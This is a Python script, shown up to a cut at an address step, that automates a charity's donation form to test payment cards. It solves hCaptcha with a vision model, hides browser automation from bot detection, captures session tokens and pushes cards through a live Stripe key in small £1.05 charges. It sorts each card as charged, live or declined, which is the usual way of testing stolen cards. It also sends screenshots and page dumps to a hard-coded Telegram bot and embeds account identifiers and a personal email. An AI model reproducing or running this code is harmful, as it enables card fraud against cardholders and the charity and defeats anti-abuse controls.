#!/usr/bin/env python3
# ============================================================
#  main.py — Beacon Forms Checker + hCaptcha Vision Solver
#  v11 — Final async fix
# ============================================================

import os
import re
import io
import json
import time
import base64
import random
import binascii
import argparse
import asyncio
import httpx
from datetime import datetime
from typing import List, Optional

import requests

# ═══════════════════ CONFIG ═══════════════════
BEACON_FORM_URL = "https://nationalemergenciestrust.beaconforms.com/form/07894983"
BEACON_PORTAL_URL = (
    "https://portal.beaconproducts.co.uk/v1/account/"
    "nationalemergenciestrust/form/07894983"
)
STRIPE_PM_URL = "https://api.stripe.com/v1/payment_methods"
STRIPE_PK = "pk_live_czbC8jKqHp2qvIxkSl5I115X"
STRIPE_ACCT = "acct_1IJ40mLBfGBUI6Mo"

SESSION_FILE = "beacon_session.json"
SCREENSHOT_DIR = "screenshots"

SHOT_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
SHOT_CHAT_ID = "6843321125"

# Vision model (OpenAI-compatible)
VISION_BASE_URL = os.environ.get("VISION_BASE_URL", "https://api.openai.com/")
VISION_API_KEY = os.environ.get("VISION_API_KEY", "")
VISION_MODEL = os.environ.get("VISION_MODEL", "gpt-4o-mini")
VISION_MODEL_DETAIL = os.environ.get("VISION_MODEL_DETAIL", "")

FORM_ID = 34672
ACCOUNT_ID = 26144
GATEWAY_ID = 1783

DEFAULT_PERSON = {
    "name": {"first": "Wafa", "last": "Bro"},
    "emails": [{"email": "wafabro9870@gmail.com"}],
    "address": [{
        "country_code": "US",
        "country": "United States of America",
        "address_line_one": "45",
        "address_line_two": "46",
        "address_line_three": "56",
        "city": "Los Angeles",
        "postal_code": "90011",
        "region": "CA",
    }],
    "contact_preferences": ["Do not contact"],
}
DEFAULT_DONATION = {
    "amount": {"value": 1.05, "currency": "GBP"},
    "covered_fee_amount": {"value": 0.05, "currency": "GBP"},
    "payment_method": ["Card"],
}

DUMMY_CARD = "4242424242424242|12|30|123"

try:
    from playwright.async_api import async_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    async_playwright = None
    HAS_PLAYWRIGHT = False


# ═══════════════════ TELEGRAM HELPERS ═══════════════════
async def tg_send_text(text: str):
    try:
        async with httpx.AsyncClient(timeout=30) as client:
            await client.post(
                f"https://api.telegram.org/bot{SHOT_BOT_TOKEN}/sendMessage",
                data={"chat_id": SHOT_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass

async def tg_send_photo(path: str, caption: str = ""):
    try:
        async with httpx.AsyncClient(timeout=60) as client:
            with open(path, "rb") as f:
                await client.post(
                    f"https://api.telegram.org/bot{SHOT_BOT_TOKEN}/sendPhoto",
                    files={"photo": f},
                    data={"chat_id": SHOT_CHAT_ID, "caption": caption[:1000]},
                )
    except Exception:
        pass

async def tg_send_document(path: str, caption: str = ""):
    try:
        async with httpx.AsyncClient(timeout=60) as client:
            with open(path, "rb") as f:
                await client.post(
                    f"https://api.telegram.org/bot{SHOT_BOT_TOKEN}/sendDocument",
                    files={"document": f},
                    data={"chat_id": SHOT_CHAT_ID, "caption": caption[:1000]},
                )
    except Exception:
        pass


# ═══════════════════ HCAPTCHA VISION SOLVER ═══════════════════
SYSTEM_PROMPT = (
    "You classify hCaptcha image tiles.\n"
    "You get ONE instruction sentence and 9 tiles numbered 0..8 in row-major order of a 3x3 grid.\n"
    "Row 0 = 0,1,2 | Row 1 = 3,4,5 | Row 2 = 6,7,8.\n"
    "The instruction changes every time: it can ask about animals, objects, colours, activities, "
    "or about LETTERS / DIGITS / SYMBOLS written on the tiles, in any language. Read it literally "
    "and apply exactly what it says to the actual tile contents.\n"
    "For letter / digit / symbol instructions: decide by the exact character drawn on each tile "
    "(check its shape, orientation and surrounding letters), ignore tiles that do not contain it, "
    "and if several tiles show the target character pick all of them.\n"
    "Reply with ONLY valid JSON, no markdown, no explanation: {\"tiles\": [indices]}\n"
    "Pick ONLY the tiles that clearly match the instruction. If none match, return {\"tiles\": []}."
)

_DETAIL_HINTS = (
    "letter", "letters", "character", "characters", "alphabet", "digit", "digits", "number", "numbers",
    "symbol", "symbols", "word", "words", "حرف", "حروف", "أحرف", "رقم", "أرقام", "ارقام",
    "رمز", "رموز", "كلمة", "كلمات", "lettre", "letras", "buchstabe", "букв", "цифр", "文字", "字母", "数字",
)


def _wants_detail(instruction: str) -> bool:
    low = (instruction or "").lower()
    return any(h in low for h in _DETAIL_HINTS)


def _shrink(png: bytes, size: int = 160, quality: int = 80) -> bytes:
    try:
        from PIL import Image
        im = Image.open(io.BytesIO(png)).convert("RGB")
        im.thumbnail((size, size))
        buf = io.BytesIO()
        im.save(buf, format="JPEG", quality=quality)
        return buf.getvalue()
    except Exception:
        return png


def _parse_tiles(text: str) -> List[int]:
    m = re.search(r"\{.*\}", text or "", re.S)
    if m:
        try:
            data = json.loads(m.group(0))
            raw = data.get("tiles", data if isinstance(data, list) else [])
            out = sorted({int(t) for t in raw if 0 <= int(t) <= 8})
            return out
        except Exception:
            pass
    nums = re.findall(r"[0-8]", text or "")
    return sorted({int(n) for n in nums})


def pick_tiles(images: List[bytes], instruction: str, model: Optional[str] = None) -> List[int]:
    if not images:
        return []
    if not VISION_API_KEY:
        print("[hcaptcha] VISION_API_KEY not set", flush=True)
        return []
    detail = _wants_detail(instruction)
    size, quality = (320, 88) if detail else (160, 80)
    content = [{"type": "text", "text": f"INSTRUCTION: {instruction}\n\nTiles (row-major 3x3):"}]
    for i, img in enumerate(images):
        data = _shrink(img, size=size, quality=quality)
        mime = "image/jpeg" if data[:2] == b"\xff\xd8" else "image/png"
        content.append({"type": "text", "text": f"TILE {i}:"})
        content.append({
            "type": "image_url",
            "image_url": {"url": f"data:{mime};base64,{base64.b64encode(data).decode()}"}
        })
    payload = {
        "model": model or (VISION_MODEL_DETAIL if (detail and VISION_MODEL_DETAIL) else VISION_MODEL),
        "messages": [
            {"role": "system", "content": SYSTEM_PROMPT},
            {"role": "user", "content": content},
        ],
        "temperature": 0,
        "max_tokens": 64,
    }
    try:
        r = requests.post(
            VISION_BASE_URL.rstrip("/") + "/chat/completions",
            headers={"Authorization": f"Bearer {VISION_API_KEY}", "Content-Type": "application/json"},
            json=payload,
            timeout=45,
        )
        r.raise_for_status()
        msg = r.json()["choices"][0]["message"]["content"]
        if isinstance(msg, list):
            msg = "".join(p.get("text", "") for p in msg if isinstance(p, dict))
        return _parse_tiles(msg)
    except Exception as e:
        print(f"[hcaptcha] vision error: {e}", flush=True)
        return []


CHALLENGE_SELS = [
    'iframe[title="Main content of the hCaptcha challenge"]',
    'iframe[title*="challenge" i]',
    'iframe[src*="hcaptcha.com"][title*="hcaptcha" i]',
]

JS_COLLECT_TILES = r"""
() => {
  const out = [];
  for (const el of document.querySelectorAll('div,li,span,button,a,img')) {
    const bg = getComputedStyle(el).backgroundImage || '';
    const src = el.tagName === 'IMG' ? (el.currentSrc || el.src || '') : '';
    const hasImg = bg.indexOf('data:image') !== -1 || src.indexOf('data:image') !== -1;
    if (!hasImg) continue;
    const r = el.getBoundingClientRect();
    if (r.width < 45 || r.height < 45) continue;
    out.push(el);
  }
  const tiles = out.filter(el => !out.some(o => o !== el && el.contains(o)));
  const rects = tiles.map(el => el.getBoundingClientRect());
  const order = tiles.map((_, i) => i).sort((a, b) => {
    const A = rects[a], B = rects[b];
    const ca = A.top + A.height / 2, cb = B.top + B.height / 2;
    if (Math.abs(ca - cb) > A.height * 0.5) return ca - cb;
    return (A.left + A.width / 2) - (B.left + B.width / 2);
  });
  const res = [];
  order.forEach((idx, pos) => {
    const el = tiles[idx];
    el.setAttribute('data-zka-tile', String(pos));
    const bg = getComputedStyle(el).backgroundImage || '';
    const src = el.tagName === 'IMG' ? (el.currentSrc || el.src || '') : '';
    const m = (bg.match(/url\("?(data:image\/[^"\)]+)/) || src.match(/^(data:image\/[^"\)]+)/) || [null, '']);
    res.push({i: pos, data: m[1] || ''});
  });
  return res;
}
"""

JS_FIND_PROMPT = r"""
() => {
  const sels = ['.prompt-text', '[class*="prompt"]', 'h2', 'h3', 'strong'];
  for (const s of sels) {
    for (const el of document.querySelectorAll(s)) {
      const t = (el.textContent || '').trim();
      if (t.length > 8 && t.length < 220) return t;
    }
  }
  let best = '';
  for (const el of document.querySelectorAll('div,p,span')) {
    if (el.children.length) continue;
    const t = (el.textContent || '').trim();
    if (t.length > best.length && t.length < 220 && /[a-z\u0600-\u06FF]/i.test(t)) best = t;
  }
  return best;
}
"""

JS_FIND_VERIFY = r"""
() => {
  document.querySelectorAll('[data-zka-verify]').forEach(e => e.removeAttribute('data-zka-verify'));
  const words = ['verify', 'تحقق', 'verificar', 'vérifier', 'bestätigen', 'verifica', 'подтвердить', '确认', '確認'];
  const cands = [...document.querySelectorAll('[role="button"], button, a')];
  for (const el of cands) {
    const t = (el.textContent || '').trim().toLowerCase();
    if (words.includes(t)) { el.setAttribute('data-zka-verify', '1'); return true; }
  }
  const alt = document.querySelector('.button-submit, [data-cy="verify-button"]');
  if (alt) { alt.setAttribute('data-zka-verify', '1'); return true; }
  return false;
}
"""


# ═══════════════════ HCAPTCHA DETECTION (async) ═══════════════════
async def _challenge_iframe(page):
    for sel in CHALLENGE_SELS:
        try:
            loc = page.locator(sel).first
            cnt = await loc.count()
            if cnt > 0:
                return loc
        except Exception:
            continue
    return None


async def _challenge_frame(page):
    loc = await _challenge_iframe(page)
    if loc is None:
        return None
    try:
        handle = await loc.element_handle(timeout=800)
        if handle is None:
            return None
        fr = await handle.content_frame()
        return fr
    except Exception:
        return None


async def _wait_challenge_frame(page, timeout: float = 15.0):
    end = time.time() + timeout
    while time.time() < end:
        fr = await _challenge_frame(page)
        if fr is not None:
            try:
                tiles = await fr.evaluate(JS_COLLECT_TILES)
                if tiles:
                    return fr
            except Exception:
                pass
        await page.wait_for_timeout(120)
    return None


async def open_checkbox(page) -> bool:
    sels = [
        'iframe[title*="checkbox" i]',
        'iframe[title*="hCaptcha" i]',
        'iframe[src*="hcaptcha.com"]',
    ]
    for sel in sels:
        try:
            loc = page.locator(sel).first
            if await loc.count() == 0:
                continue
            handle = await loc.element_handle(timeout=800)
            if handle is None:
                continue
            fr = await handle.content_frame()
            if fr is None:
                continue
            box = fr.locator("#checkbox")
            if await box.count() > 0:
                await box.first.click(timeout=4000)
                return True
        except Exception:
            continue
    return False


async def _collect(frame):
    raw = await frame.evaluate(JS_COLLECT_TILES) or []
    images, indices = [], []
    for item in raw:
        data = item.get("data") or ""
        if "," in data:
            try:
                images.append(base64.b64decode(data.split(",", 1)[1]))
                indices.append(item["i"])
                continue
            except (binascii.Error, ValueError):
                pass
        try:
            el = frame.locator(f'[data-zka-tile="{item["i"]}"]').first
            images.append(await el.screenshot(timeout=4000))
            indices.append(item["i"])
        except Exception:
            pass
    return images, indices


async def _boxes(frame, indices):
    out = {}
    for i in indices:
        try:
            b = await frame.locator(f'[data-zka-tile="{i}"]').first.bounding_box()
            if b:
                out[i] = b
        except Exception:
            pass
    return out


async def _click_at(page, box):
    x = box["x"] + box["width"] * random.uniform(0.35, 0.65)
    y = box["y"] + box["height"] * random.uniform(0.35, 0.65)
    await page.mouse.move(x, y, steps=random.randint(5, 11))
    await page.wait_for_timeout(random.randint(20, 70))
    await page.mouse.down()
    await page.wait_for_timeout(random.randint(20, 50))
    await page.mouse.up()
    await page.wait_for_timeout(random.randint(60, 160))


async def _done(page) -> bool:
    loc = await _challenge_iframe(page)
    if loc is None:
        return True
    try:
        return not await loc.is_visible()
    except Exception:
        return True


async def solve_hcaptcha_async(page, max_rounds: int = 5,
                                auto_open: bool = True,
                                settle: float = 1.0) -> bool:
    def _log(m):
        print(m, flush=True)

    if auto_open:
        cf = await _challenge_frame(page)
        if cf is None:
            await page.wait_for_timeout(300)
            try:
                await open_checkbox(page)
            except Exception:
                pass

    for round_no in range(1, max_rounds + 1):
        frame = await _wait_challenge_frame(page, timeout=15 if round_no == 1 else 8)
        if frame is None:
            if await _done(page):
                _log("[hcaptcha] solved (no challenge shown)")
                return True
            _log("[hcaptcha] challenge frame not found")
            return False

        try:
            prompt = (await frame.evaluate(JS_FIND_PROMPT) or "").strip()
        except Exception:
            prompt = ""
        if not prompt:
            _log("[hcaptcha] prompt not found, retrying")
            await page.wait_for_timeout(500)
            continue

        try:
            images, indices = await _collect(frame)
        except Exception as e:
            _log(f"[hcaptcha] collect err: {e}")
            await page.wait_for_timeout(400)
            continue

        if len(images) < 4:
            _log(f"[hcaptcha] only {len(images)} tiles, retrying")
            await page.wait_for_timeout(400)
            continue

        picked = await asyncio.to_thread(pick_tiles, images, prompt)
        chosen = sorted(set(indices[p] for p in picked if 0 <= p < len(indices)))
        _log(f"[hcaptcha] round {round_no}: prompt={prompt!r} -> tiles={chosen}")

        boxes = await _boxes(frame, chosen)
        for i in chosen:
            if i in boxes:
                await _click_at(page, boxes[i])

        await page.wait_for_timeout(random.randint(150, 350))

        try:
            has_btn = await frame.evaluate(JS_FIND_VERIFY)
            if has_btn:
                btn = frame.locator('[data-zka-verify="1"]').first
                b = await btn.bounding_box()
                if b:
                    await _click_at(page, b)
                else:
                    await btn.click(timeout=3000)
        except Exception:
            pass

        await page.wait_for_timeout(int(settle * 1000))

        if await _done(page):
            _log("[hcaptcha] solved")
            return True

        await page.wait_for_timeout(random.randint(400, 900))

    _log("[hcaptcha] failed after all rounds")
    return False


# ═══════════════════ SESSION CLASS ═══════════════════
class BeaconSession:
    def __init__(self, jwt: str, submission_id: str, hcaptcha_token: str,
                 fingerprint: str, person: dict = None, donation: dict = None,
                 gateway_id: int = GATEWAY_ID):
        self.jwt = jwt
        self.submission_id = submission_id
        self.hcaptcha_token = hcaptcha_token
        self.fingerprint = fingerprint
        self.person = person or DEFAULT_PERSON
        self.donation = donation or DEFAULT_DONATION
        self.gateway_id = gateway_id
        self.jwt_iat = None
        self.jwt_exp = None
        self.captcha_ts = time.time()
        self._parse_jwt()

    def _parse_jwt(self):
        try:
            payload = self.jwt.split(".")[1]
            payload += "=" * (-len(payload) % 4)
            d = json.loads(base64.urlsafe_b64decode(payload))
            self.jwt_iat = d.get("iat")
            self.jwt_exp = d.get("exp")
        except Exception:
            pass

    def jwt_valid(self) -> bool:
        if not self.jwt_exp:
            return False
        return time.time() < self.jwt_exp - 60

    def captcha_valid(self, max_age=280) -> bool:
        return (time.time() - self.captcha_ts) < max_age

    def to_dict(self) -> dict:
        return {
            "jwt": self.jwt, "submission_id": self.submission_id,
            "hcaptcha_token": self.hcaptcha_token, "fingerprint": self.fingerprint,
            "person": self.person, "donation": self.donation,
            "gateway_id": self.gateway_id,
            "jwt_iat": self.jwt_iat, "jwt_exp": self.jwt_exp,
            "captcha_ts": self.captcha_ts,
        }

    @classmethod
    def from_dict(cls, d: dict) -> "BeaconSession":
        s = cls(jwt=d["jwt"], submission_id=d["submission_id"],
                hcaptcha_token=d["hcaptcha_token"], fingerprint=d["fingerprint"],
                person=d.get("person", DEFAULT_PERSON),
                donation=d.get("donation", DEFAULT_DONATION),
                gateway_id=d.get("gateway_id", GATEWAY_ID))
        s.jwt_iat = d.get("jwt_iat")
        s.jwt_exp = d.get("jwt_exp")
        s.captcha_ts = d.get("captcha_ts", time.time())
        return s


# ═══════════════════ CLASSIFY ═══════════════════
def classify_beacon(status_code: int, body_text: str) -> dict:
    low = (body_text or "").lower()
    try:
        j = json.loads(body_text)
    except Exception:
        j = {}
    if j.get("success") or j.get("charge_id") or '"status":"succeeded"' in low:
        return {"status": "CHARGE", "message": "CHARGE 1.05 GBP", "raw": body_text[:300]}
    if "insufficient" in low:
        return {"status": "LIVE", "message": "INSUFFICIENT_FUNDS", "raw": body_text[:300]}
    if any(k in low for k in ["3ds", "authentication_required", "requires_action", "challenge"]):
        return {"status": "OTP_REQUIRED", "message": "3DS_REQUIRED", "raw": body_text[:300]}
    if any(k in low for k in ["declined", "do not honor", "card_declined", "generic_decline"]):
        return {"status": "DECLINED", "message": "DECLINED", "raw": body_text[:300]}
    return {"status": "ERROR", "message": (body_text or f"HTTP {status_code}")[:200], "raw": body_text[:300]}


# ═══════════════════ CHECKER ═══════════════════
class BeaconChecker:
    def __init__(self, session: BeaconSession, proxy: str = None):
        self.session = session
        self.client = httpx.Client(timeout=40, headers={
            "user-agent": (
                "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"
            ),
        })
        self.proxy = proxy

    def _tokenize_stripe(self, cc: str, mm: str, yy: str, cvv: str):
        addr = self.session.person["address"][0]
        name = self.session.person["name"]
        data = {
            "type": "card",
            "billing_details[name]": f'{name["first"]} {name["last"]}',
            "billing_details[address][line1]": addr["address_line_one"],
            "billing_details[address][line2]": addr.get("address_line_two", ""),
            "billing_details[address][city]": addr["city"].strip(),
            "billing_details[address][postal_code]": addr["postal_code"],
            "billing_details[address][country]": addr["country_code"],
            "card[number]": cc, "card[cvc]": cvv,
            "card[exp_month]": str(int(mm)), "card[exp_year]": str(yy),
            "payment_user_agent": "stripe.js/39f32da95d; stripe-js-v3/39f32da95d; split-card-element",
            "referrer": "https://nationalemergenciestrust.beaconforms.com",
            "key": STRIPE_PK, "_stripe_account": STRIPE_ACCT,
            "radar_options[hcaptcha_token]": self.session.hcaptcha_token,
        }
        try:
            r = self.client.post(STRIPE_PM_URL, data=data)
            if r.status_code == 200:
                return r.json().get("id"), None
            return None, f"HTTP {r.status_code}: {r.text[:200]}"
        except Exception as e:
            return None, str(e)[:200]

    def _post_charge(self, pm_id: str):
        body = {
            "charge_details": {"provider": "stripe",
                "payment_gateway_id": self.session.gateway_id,
                "payment_method_id": pm_id},
            "id": self.session.submission_id,
            "token": self.session.jwt,
            "person": self.session.person,
            "donation_payment": self.session.donation,
            "donation_subscription": None,
            "hcaptcha_token": self.session.hcaptcha_token,
            "is_embedded_form": False,
            "fingerprint": self.session.fingerprint,
        }
        headers = {
            "content-type": "application/json",
            "accept": "application/json, text/plain, */*",
            "origin": "https://nationalemergenciestrust.beaconforms.com",
            "referer": "https://nationalemergenciestrust.beaconforms.com/",
        }
        try:
            r = self.client.post(BEACON_PORTAL_URL, json=body, headers=headers)
            return r.status_code, r.text
        except Exception as e:
            return 0, str(e)[:200]

    def check_card(self, card_input: str) -> dict:
        parts = card_input.replace("/", "|").split("|")
        if len(parts) < 4:
            return {"status": "ERROR", "message": "INVALID_FORMAT", "card": card_input}
        cc, mm, yy, cvv = (p.strip() for p in parts[:4])
        if len(yy) == 2:
            yy = "20" + yy
        t0 = time.time()
        if not self.session.jwt_valid():
            return {"status": "ERROR", "message": "SESSION_EXPIRED_JWT", "card": card_input,
                    "elapsed": round(time.time() - t0, 2)}
        if not self.session.captcha_valid():
            return {"status": "ERROR", "message": "SESSION_EXPIRED_CAPTCHA", "card": card_input,
                    "elapsed": round(time.time() - t0, 2)}
        pm, err = self._tokenize_stripe(cc, mm, yy, cvv)
        if not pm:
            return {"status": "ERROR", "message": f"TOKENIZE_FAIL: {err}",
                    "card": card_input, "elapsed": round(time.time() - t0, 2)}
        sc, body = self._post_charge(pm)
        result = classify_beacon(sc, body)
        result["card"] = card_input
        result["elapsed"] = round(time.time() - t0, 2)
        result["pm_id"] = pm
        return result


# ═══════════════════ SESSION BUILDER ═══════════════════
class BeaconSessionBuilder:
    def __init__(self, debug=True, proxy=None, headless=True,
                 person=None, donation=None):
        self.debug = debug
        self.proxy = proxy
        self.headless = headless
        self.person = person or DEFAULT_PERSON
        self.donation = donation or DEFAULT_DONATION

    def _log(self, m):
        if self.debug:
            print(f"[BEACON-BUILD] {m}", flush=True)

    async def _shot(self, page, name):
        try:
            os.makedirs(SCREENSHOT_DIR, exist_ok=True)
            path = os.path.join(SCREENSHOT_DIR, f"{name}_{int(time.time())}.png")
            await page.screenshot(path=path, full_page=True)
            self._log(f"screenshot → {path}")
            await tg_send_photo(path, caption=f"Beacon: {os.path.basename(path)}")
            return path
        except Exception as e:
            self._log(f"screenshot fail: {e}")
            return None

    async def _dump_page_to_tg(self, page, tag="dump"):
        try:
            data = await page.evaluate("""() => {
                const r = {};
                r.url = location.href;
                r.title = document.title;
                r.buttons = [...document.querySelectorAll('button, [role="button"]')].map((b, i) => ({
                    i, text: (b.innerText||'').trim().slice(0,80),
                    visible: b.offsetParent !== null,
                }));
                r.inputs = [...document.querySelectorAll('input, textarea, select')].map((el, i) => ({
                    i, tag: el.tagName.toLowerCase(), type: el.type || null,
                    name: el.name || null, id: el.id || null,
                    placeholder: el.placeholder || null,
                    aria: el.getAttribute('aria-label'),
                    visible: el.offsetParent !== null,
                }));
                r.iframes = [...document.querySelectorAll('iframe')].map((f, i) => ({
                    i, src: (f.src||'').slice(0,150), name: f.name||null,
                    title: f.title||null, visible: f.offsetParent !== null,
                }));
                return r;
            }""")
            os.makedirs(SCREENSHOT_DIR, exist_ok=True)
            path = os.path.join(SCREENSHOT_DIR, f"{tag}_{int(time.time())}.json")
            with open(path, "w") as f:
                json.dump(data, f, indent=2, ensure_ascii=False)
            await tg_send_document(path, caption=f"Beacon {tag}")
            self._log(f"dumped page → {path}")
            return path
        except Exception as e:
            self._log(f"dump_page fail: {e}")
            return None

    def _collect_frames(self, page):
        all_f = list(page.frames)
        try:
            for f in list(page.frames):
                if hasattr(f, "child_frames"):
                    for cf in f.child_frames:
                        if cf not in all_f:
                            all_f.append(cf)
        except Exception:
            pass
        return all_f

    async def build(self, dummy_card: str = DUMMY_CARD) -> BeaconSession:
        if not HAS_PLAYWRIGHT:
            raise RuntimeError("playwright not installed")

        captured = {"jwt": None, "submission_id": None,
                    "hcaptcha_token": None, "fingerprint": None}
        portal_requests = []
        portal_responses = []

        async with async_playwright() as pw:
            launch_args = [
                "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
                "--disable-gpu", "--disable-blink-features=AutomationControlled",
                "--window-size=430,932",
            ]
            proxy_cfg = None
            if self.proxy:
                launch_args.append(f"--proxy-server={self.proxy}")
                proxy_cfg = {"server": self.proxy}
            browser = await pw.chromium.launch(headless=self.headless, args=launch_args)
            try:
                ctx_kwargs = dict(
                    user_agent=(
                        "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                        "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"
                    ),
                    viewport={"width": 430, "height": 932},
                    locale="en-US", timezone_id="America/New_York",
                    is_mobile=True, has_touch=True, device_scale_factor=2,
                )
                if proxy_cfg:
                    ctx_kwargs["proxy"] = proxy_cfg
                ctx = await browser.new_context(**ctx_kwargs)
                await ctx.add_init_script("""
                    Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                    Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                    Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                """)
                page = await ctx.new_page()

                async def on_request(req):
                    url = req.url
                    if "portal.beaconproducts.co.uk" in url and "/form/" in url and req.method == "POST":
                        try:
                            pd = req.post_data
                            if pd:
                                portal_requests.append(pd)
                                j = json.loads(pd)
                                captured["jwt"] = j.get("token")
                                captured["submission_id"] = j.get("id")
                                captured["hcaptcha_token"] = j.get("hcaptcha_token")
                                captured["fingerprint"] = j.get("fingerprint")
                                self._log(f"✓ captured /portal POST: sub={captured['submission_id']}")
                        except Exception as e:
                            self._log(f"portal parse err: {e}")

                async def on_response(resp):
                    try:
                        if "portal.beaconproducts.co.uk" in resp.url and "/form/" in resp.url:
                            body = await resp.text()
                            portal_responses.append({"status": resp.status, "body": body})
                            self._log(f"✓ /portal RESPONSE: status={resp.status} body={body[:200]}")
                    except Exception as e:
                        self._log(f"resp parse err: {e}")

                page.on("request", on_request)
                page.on("response", on_response)

                await page.goto(BEACON_FORM_URL, wait_until="domcontentloaded", timeout=60000)
                await page.wait_for_timeout(4000)
                self._log("page loaded")

                async def click_text(text, timeout=6000):
                    try:
                        btn = page.locator(f'button:has-text("{text}")').first
                        if await btn.count() > 0:
                            await btn.scroll_into_view_if_needed()
                            await page.wait_for_timeout(200)
                            await btn.click(timeout=timeout)
                            self._log(f"clicked '{text}'")
                            return True
                    except Exception as e:
                        self._log(f"click_text '{text}' fail: {e}")
                    return False

                async def fill_by_label(label_text, value):
                    if not value:
                        return False
                    for sel in [f'input[aria-label*="{label_text}" i]',
                                f'input[placeholder*="{label_text}" i]']:
                        try:
                            loc = page.locator(sel).first
                            if await loc.count() > 0:
                                await loc.scroll_into_view_if_needed()
                                await loc.click()
                                await page.wait_for_timeout(100)
                                await loc.fill("")
                                await loc.type(value, delay=30)
                                self._log(f"filled '{label_text}' = {value}")
                                return True
                        except Exception:
                            continue
                    try:
                        lbl = page.locator(f'label:has-text("{label_text}")').first
                        if await lbl.count() > 0:
                            inp = lbl.locator('xpath=following::input[1]').first
                            if await inp.count() > 0:
                                await inp.scroll_into_view_if_needed()
                                await inp.click()
                                await page.wait_for_timeout(100)
                                await inp.fill("")
                                await inp.type(value, delay=30)
                                self._log(f"filled '{label_text}' = {value}")
                                return True
                    except Exception:
                        pass
                    return False

                async def select_mui_dropdown(label_text, option_text):
                    try:
                        opened = False
                        for role in ["combobox", "button", "listbox"]:
                            try:
                                cands = page.locator(f'div[role="{role}"]')
                                cnt = await cands.count()
                                for i in range(cnt):
                                    c = cands.nth(i)
                                    try:
                                        parent = c.locator(
                                            f'xpath=ancestor::div[contains(@class,"MuiFormControl")][.//label[contains(text(),"{label_text}")]]'
                                        ).first
                                        if await parent.count() > 0:
                                            await c.scroll_into_view_if_needed()
                                            await c.click()
                                            await page.wait_for_timeout(500)
                                            opened = True
                                            break
                                    except Exception:
                                        continue
                                if opened:
                                    break
                            except Exception:
                                continue
                        if not opened:
                            return False
                        for opt_sel in [
                            f'li[role="option"]:has-text("{option_text}")',
                            f'div[role="option"]:has-text("{option_text}")',
                            f'li:has-text("{option_text}")',
                        ]:
                            try:
                                opt = page.locator(opt_sel).first
                                if await opt.count() > 0:
                                    await opt.scroll_into_view_if_needed()
                                    await opt.click()
                                    await page.wait_for_timeout(300)
                                    self._log(f"selected '{option_text}'")
                                    return True
                            except Exception:
                                continue
                        return False
                    except Exception as e:
                        self._log(f"select_mui_dropdown err: {e}")
                        return False

                async def find_stripe_frames():
                    card_frame = exp_frame = cvc_frame = None
                    for f in self._collect_frames(page):
                        fu = (f.url or "")
                        if "js.stripe.com" not in fu:
                            continue
                        try:
                            if card_frame is None and await f.locator(
                                'input[name="cardnumber"], input[name="cardNumber"], input[autocomplete="cc-number"]'
                            ).count() > 0:
                                card_frame = f
                                continue
                            if exp_frame is None and await f.locator(
                                'input[name="exp-date"], input[name="expDate"], input[autocomplete="cc-exp"]'
                            ).count() > 0:
                                exp_frame = f
                                continue
                            if cvc_frame is None and await f.locator(
                                'input[name="cvc"], input[name="cvv"], input[autocomplete="cc-csc"]'
                            ).count() > 0:
                                cvc_frame = f
                                continue
                        except Exception:
                            continue
                    return card_frame, exp_frame, cvc_frame

                # 1. SINGLE
                await click_text("SINGLE")
                await page.wait_for_timeout(800)

                # 2. OTHER + amount
                await click_text("OTHER")
                await page.wait_for_timeout(800)
                try:
                    amt = page.locator('input[placeholder*="Enter your own amount" i]').first
                    if await amt.count() > 0:
                        await amt.scroll_into_view_if_needed()
                        await amt.click()
                        await amt.fill("")
                        await amt.type("1.00", delay=40)
                        self._log("amount = 1.00")
                except Exception as e:
                    self._log(f"amount err: {e}")
                await page.wait_for_timeout(500)

                # 3. name + email
                first = self.person["name"]["first"]
                last = self.person["name"]["last"]
                email = self.person["emails"][0]["email"]
                await fill_by_label("First name", first)
                await fill_by_label("Last name", last)
                await fill_by_label("Email address", email)
                await page.wait_for_timeout(600)

                # 4. fees checkbox
                try:
                    fees_cb = page.locator('input[type="checkbox"]').nth(8)
                    if await fees_cb.count() > 0:
                        if not await fees_cb.is_checked():
                            await fees_cb.click()
                            self._log("fees enabled")
                except Exception as e:
                    self._log(f"fees err: {e}")

                # 5. CREDIT / DEBIT CARD
                await click_text("CREDIT / DEBIT CARD")
                await page.wait_for_timeout(3000)

                # 6. Stripe iframes
                card_frame = exp_frame = cvc_frame = None
                for attempt in range(60):
                    card_frame, exp_frame, cvc_frame = await find_stripe_frames()
                    if card_frame and exp_frame and cvc_frame:
                        break
                    if attempt == 20:
                        self._log(f"waiting stripe frames: card={bool(card_frame)} exp={bool(exp_frame)} cvc={bool(cvc_frame)}")
                    await page.wait_for_timeout(500)

                if not (card_frame and exp_frame and cvc_frame):
                    await self._shot(page, "no_stripe_frames_final")
                    await self._dump_page_to_tg(page, "no_stripe_frames")
                    raise RuntimeError("Stripe iframes not found after 30s")

                self._log("✓ Stripe iframes found")

                # 7. type card
                dummy_parts = dummy_card.split("|")
                cc, mm, yy, cvv = dummy_parts[0], dummy_parts[1], dummy_parts[2][-2:], dummy_parts[3]

                async def type_card_field(frame, selectors, value):
                    for sel in selectors:
                        try:
                            loc = frame.locator(sel).first
                            if await loc.count() > 0:
                                await loc.click()
                                await page.wait_for_timeout(150)
                                await page.keyboard.press("Control+A")
                                await page.keyboard.press("Delete")
                                await page.wait_for_timeout(100)
                                await page.keyboard.type(value, delay=50)
                                await page.keyboard.press("Tab")
                                await page.wait_for_timeout(200)
                                return True
                        except Exception:
                            continue
                    return False

                await type_card_field(card_frame,
                    ['input[name="cardnumber"]', 'input[name="cardNumber"]',
                     'input[autocomplete="cc-number"]', 'input'], cc)
                await type_card_field(exp_frame,
                    ['input[name="exp-date"]', 'input[name="expDate"]',
                     'input[autocomplete="cc-exp"]', 'input'], f"{mm}/{yy}")
                await type_card_field(cvc_frame,
                    ['input[name="cvc"]', 'input[name="cvv"]',
                     'input[autocomplete="cc-csc"]', 'input'], cvv)
                await page.wait_for_timeout(800)
                self._log("✓ card typed")

                # 8. address
